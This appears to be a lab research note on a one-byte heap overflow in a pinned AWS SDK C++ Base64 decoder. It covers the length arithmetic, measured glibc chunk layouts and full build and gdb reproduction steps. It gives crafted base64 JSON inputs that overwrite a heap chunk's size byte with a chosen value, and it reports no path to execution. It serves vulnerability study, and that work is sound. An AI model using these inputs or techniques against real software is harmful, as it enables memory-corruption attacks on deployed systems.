# Heap layout of the chosen-byte OOB write (2026-11-30)

Scope: pinned vulnerable `Base64.cpp` reached from the generated REST-JSON
model `JsonBlobsResult.cpp:27` with a wire-format JSON blob. Plain (no ASan)
generated-client build, glibc 2.39 / x86-64 / g++ 13.3, `-g -O0 -DNDEBUG
-ffunction-sections -Wl,--gc-sections`, lab `Aws::Malloc`/`Free` = `malloc`/`free`.

## Arithmetic of the write

`Base64.cpp:123-139`: `CalculateBase64DecodedLength` returns
`len*3/4 - padding` (floor, padding 1 or 2 for trailing `=`).
`Base64.cpp:91-121`: decode loop runs `blockCount = len/4` complete 4-char
blocks and writes 3 bytes per block (indices `0..3k-1`).
For `len = 4k+1` with trailing `=`: allocated `n = 3k-1`, loop writes `3k`
bytes → exactly one byte OOB at index `n`. Its value is
`(value3 & 0x03) << 6 | value4` of the last full block; any byte `0x00..0xff`
is reachable (value3 index mod 4 selects the high two bits, value4 selects
the low six).

## Consumer behavior: where the byte actually lands

glibc `request2size(n) >= n + 8`, so `usable = request2size(n) - 8 >= n`,
with equality iff `n ≡ 8 (mod 16)` (for n above the 32-byte minimum chunk).
A write at index `n` therefore reaches only one of two places:

1. Intra-chunk slack (`usable > n`): harmless, no metadata touched.
2. Low byte of the *next* chunk's size word (`usable == n`).

Measured, both through the generated model with `{"data":...}`:

- k=1, `{"data":"AABa="}`: `n=2`, chunk size at `buf-8` = `0x21` (32 bytes,
  usable 24). Chosen `0x5a` sits at index 2, inside the same chunk's user
  bytes (`x/4gx buf` = `0x00000000005a0000`). No metadata change.
  Evidence: `layout-k1-slack.out`.
- k=19, 72×`A` + `AABa` + `=` (77 chars): `n=56`, chunk size `0x41` (64 bytes,
  usable exactly 56). At `buf+48`, next chunk size = `0xea11` before the
  write (top chunk: `0xea10 | PREV_INUSE`), `0xea5a` after; `buf[56] = 0x5a`.
  This is chosen-byte corruption of a real heap size word from a wire JSON
  blob. Evidence: `layout-k19-size-field.out`.

The ASan arm reports `WRITE of size 1`, 0 bytes after a 56-byte region at
`Base64.cpp:115` for the same 77-char blob (`client-k19-5a.out`); the fixed
arm returns `decoded=0` with no ASan (`client-fixed-k19.out`).

## Ceiling

A single byte one past the requested size can never reach a pointer field:
glibc guarantees at least `n` usable bytes, so the next addressable metadata
is the next chunk's size word, 8+ bytes before that chunk's user data. The
observed corrupted word is a size, not a length/pointer consumed as an address.
Size corruption can in principle enable overlapping chunks, but this pinned
generated client has no allocation/free sequence between the write and exit
that consumes the corrupted size as control flow: after `Decode` returns the
model only holds the buffer, `main` prints `GetLength()`, and destruction
frees the chunk. No saved RIP, function pointer, marker, loopback listener or
command side effect exists. **R5 stays NO**; this is rung-4 mechanics with a
tuned allocation size, not a demonstrated path to execution.

## Reproduce

Plain build (same sources/include set as `build-client.sh`, ASan flag removed):

```
cd lab/frontier/awssdkbase642shell
SDK=work/sdk/aws-sdk-cpp-2857dbc70b4b780810e304ba14514fa52d932a23
GEN=$SDK/generated/protocol-tests/test-clients/aws-cpp-sdk-rest-json-protocol
CORE=$SDK/src/aws-cpp-sdk-core
INCS=$(find work -type d -name include -print | while read -r d; do printf -- '-I %s ' "$d"; done)
g++ -std=c++11 -g -O0 -DNDEBUG -ffunction-sections -fdata-sections -Wl,--gc-sections \
  -I "$CORE/include" -I "$CORE/source/external/cjson" -I "$GEN/include" $INCS \
  -I harness/generated -o work/generated-client-plain \
  harness/generated_client_harness.cpp "$GEN/source/model/JsonBlobsResult.cpp" \
  "$CORE/source/utils/base64/Base64.cpp" "$CORE/source/utils/HashingUtils.cpp" \
  "$CORE/source/utils/json/JsonSerializer.cpp" "$CORE/source/external/cjson/cJSON.cpp"
B64=$(python3 -c 'print("A"*72 + "AABa" + "=")')   # 77 chars, k=19
gdb -q -batch -ex 'b Base64.cpp:97' -ex 'b Base64.cpp:120' -ex 'run' \
  -ex 'p buffer.m_data.get()' \
  -ex 'p/x *(unsigned long*)((char*)buffer.m_data.get()-8)' \
  -ex 'x/2gx buffer.m_data.get()+48' -ex 'c' \
  -ex 'x/2gx buffer.m_data.get()+48' \
  -ex 'p/x buffer.m_data.get()[56]' \
  --args ./work/generated-client-plain "{\"data\":\"$B64\"}"
```

Expected: buffer length 56; chunk size `0x41`; next size `0xea11` before and
`0xea5a` after (addresses and top-chunk magnitude vary by process, the low
byte transition to `0x5a` does not). The k=1 slack case uses
`{"data":"AABa="}` and the same breakpoints.
